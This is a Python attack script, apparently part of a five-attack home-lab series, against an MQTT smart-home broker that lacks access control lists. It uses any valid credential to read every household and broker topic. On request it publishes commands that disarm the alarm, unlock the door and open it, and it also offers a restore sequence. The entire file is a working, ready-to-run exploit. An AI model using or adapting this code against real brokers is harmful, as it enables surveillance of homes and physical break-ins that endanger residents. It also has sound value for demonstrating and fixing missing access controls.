#!/usr/bin/env python3
"""
Attack 2/5: No-ACL house takeover (TLS intact).

Against config_no_acl (TLS on 8883, password auth, no ACLs), any valid
credential has full pub/sub: it can read all of smarthome/# and $SYS/#, and
command everything (disarm, unlock, open).

Usage:
  MQTT_TAKEOVER_PASSWORD=... python3 no_acl_takeover.py --user guest
  MQTT_TAKEOVER_PASSWORD=... python3 no_acl_takeover.py --user guest --takeover
  MQTT_TAKEOVER_PASSWORD=... python3 no_acl_takeover.py --user guest --restore
"""

import argparse
import os
import sys
import time
from datetime import datetime
from typing import List, Tuple

from attacks.attacks_utils import connect, get_password, teardown

BROKER_IP: str = "192.168.0.16"
HOSTNAME: str = "pi5mqttserver.local"    # cert SAN covers this name and the IP
PORT: int = 8883                         # TLS credentials are NOT sniffable
CA_FILE: str = os.path.expanduser("~/mqtt-ca/ca.crt")

STATE_WILDCARD: str = "smarthome/#"      # no ACL -> read all household state
SYS_WILDCARD: str = "$SYS/#"             # no ACL -> read broker internals too

# (topic, payload) command steps. Disarm BEFORE opening a locked door.
TAKEOVER_SEQUENCE: List[Tuple[str, str]] = [
    ("smarthome/alarm/actions", "DISARM"),
    ("smarthome/door/lock", "UNLOCK"),
    ("smarthome/door/position", "OPEN"),
]
# Undo. LOCK is rejected while the door is open, so CLOSE first.
RESTORE_SEQUENCE: List[Tuple[str, str]] = [
    ("smarthome/door/position", "CLOSED"),
    ("smarthome/door/lock", "LOCK"),
    ("smarthome/alarm/actions", "ARM"),
    ("smarthome/led/actions", "OFF"),
]

QOS: int = 1
PUB_TIMEOUT: int = 5


def dump_state(client, timeout: int) -> None:
    """Subscribe smarthome/# and $SYS/# and print what a no-ACL cred can read."""
    def on_message(client, userdata, msg):
        ts = datetime.now().strftime("%H:%M:%S")
        payload = msg.payload.decode("utf-8", "replace")
        print(f"  {ts}  {msg.topic}: {payload!r} (retain={int(msg.retain)})", file=sys.stderr, flush=True)

    def on_subscribe(client, userdata, mid, reason_code_list, properties):
        topics = [STATE_WILDCARD, SYS_WILDCARD]
        for topic, rc in zip(topics, reason_code_list):
            status = "DENIED" if rc.is_failure else f"granted (qos {int(rc.value)})"
            print(f"[subscribe] {topic}: {status}", file=sys.stderr, flush=True)

    client.on_message = on_message
    client.on_subscribe = on_subscribe
    client.subscribe([(STATE_WILDCARD, QOS), (SYS_WILDCARD, QOS)])
    print(f"[read] subscribed {STATE_WILDCARD} and {SYS_WILDCARD}; listening {timeout}s...", file=sys.stderr, flush=True)
    time.sleep(timeout)


def run_sequence(client, sequence: List[Tuple[str, str]], label: str) -> None:
    for topic, payload in sequence:
        info = client.publish(topic, payload=payload, qos=QOS, retain=False)
        try:
            info.wait_for_publish(timeout=PUB_TIMEOUT)
            ok = info.is_published()
        except Exception:
            ok = False
        print(f"[{label}] {topic} <- {payload!r} {'sent' if ok else 'NOT confirmed'}", file=sys.stderr, flush=True)


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(description="no-ACL house takeover over TLS (any valid credential owns the house)")
    p.add_argument("--user", required=True, help="a valid (even low-privilege) MQTT username")
    p.add_argument("--password", help="password for --user (else $MQTT_TAKEOVER_PASSWORD / prompt)")
    p.add_argument("--host", default=HOSTNAME, help=f"broker host, must match the cert SAN (default {HOSTNAME})")
    p.add_argument("--ca", default=CA_FILE, help=f"CA cert file (default {CA_FILE})")
    p.add_argument("--read-timeout", type=int, default=5, help="seconds to listen on smarthome/# + $SYS/# (default 5)")
    p.add_argument("--takeover", action="store_true", help="actuate the break-in: DISARM -> UNLOCK -> OPEN")
    p.add_argument("--restore", action="store_true", help="undo: CLOSE -> LOCK -> ARM -> LED OFF")
    return p.parse_args()


def main() -> int:
    args = parse_args()
    password = args.password or get_password(args.user, env_var="MQTT_TAKEOVER_PASSWORD")

    client = connect(args.host, PORT, args.user, password, ca_file_path=args.ca, label="takeover")
    if client is None:
        return 1

    try:
        dump_state(client, args.read_timeout)
        if args.restore:
            run_sequence(client, RESTORE_SEQUENCE, "restore")
        if args.takeover:
            run_sequence(client, TAKEOVER_SEQUENCE, "takeover")
    finally:
        teardown(client)
    return 0


if __name__ == "__main__":
    sys.exit(main())
